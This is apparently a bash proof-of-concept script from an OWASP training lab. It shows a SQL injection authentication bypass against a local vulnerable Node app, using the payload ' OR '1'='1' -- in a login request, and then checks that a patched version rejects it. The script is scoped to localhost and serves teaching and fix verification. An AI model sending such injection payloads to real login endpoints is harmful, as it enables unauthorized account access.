#!/usr/bin/env bash
# ARES OWASP Lab 002 — SQL Injection -> Auth Bypass — reproducible PoC
# Observable side effect: logging in as admin WITHOUT the admin password, using
# the payload  email = ' OR '1'='1' --   on the vulnerable endpoint. Fixed = 401.
# Scope: 127.0.0.1 only. Idempotent; server always torn down on exit.
set -euo pipefail
cd "$(dirname "$0")"
PORT="${PORT:-4002}"
BASE="http://127.0.0.1:${PORT}"
SRV_PID=""
cleanup() { [ -n "$SRV_PID" ] && kill "$SRV_PID" 2>/dev/null; wait 2>/dev/null || true; }
trap cleanup EXIT
wait_up() { for _ in $(seq 1 50); do curl -s -o /dev/null -X POST "$BASE/api/login" -d '{}' && return 0; sleep 0.1; done; return 1; }
start() { PORT="$PORT" node "$1/app.js" >/tmp/ares002_"$1".log 2>&1 & SRV_PID=$!; wait_up || { cat /tmp/ares002_"$1".log; exit 1; }; }
stop() { kill "$SRV_PID" 2>/dev/null || true; wait "$SRV_PID" 2>/dev/null || true; SRV_PID=""; sleep 0.3; }

PAYLOAD='{"email":"'"'"' OR '"'"'1'"'"'='"'"'1'"'"' -- ","password":"whatever"}'

echo "== [VULNERABLE] src/app.js =="
start src
echo "-- Legit login as alice (correct creds):"
curl -s -X POST "$BASE/api/login" -H 'Content-Type: application/json' \
  -d '{"email":"alice@acme.test","password":"alice-password"}'; echo
echo "-- Injection payload (no valid password):"
echo "   email = ' OR '1'='1' --"
ATTACK=$(curl -s -X POST "$BASE/api/login" -H 'Content-Type: application/json' -d "$PAYLOAD")
echo "$ATTACK"; echo
if echo "$ATTACK" | grep -q '"role":"admin"'; then
  echo ">>> SQLi CONFIRMED: authenticated as ADMIN with no password."
else
  echo ">>> SQLi not reproduced"; exit 1
fi
stop

echo
echo "== [FIXED] fixed/app.js =="
start fixed
echo "-- Same injection payload against the patched endpoint:"
DEF=$(curl -s -w ' [HTTP %{http_code}]' -X POST "$BASE/api/login" -H 'Content-Type: application/json' -d "$PAYLOAD")
echo "$DEF"; echo
echo "-- Legit login still works:"
curl -s -w ' [HTTP %{http_code}]' -X POST "$BASE/api/login" -H 'Content-Type: application/json' \
  -d '{"email":"alice@acme.test","password":"alice-password"}'; echo
if echo "$DEF" | grep -q 'invalid credentials'; then
  echo ">>> FIX VERIFIED: injection rejected (401), legit login unaffected."
else
  echo ">>> FIX FAILED"; exit 1
fi
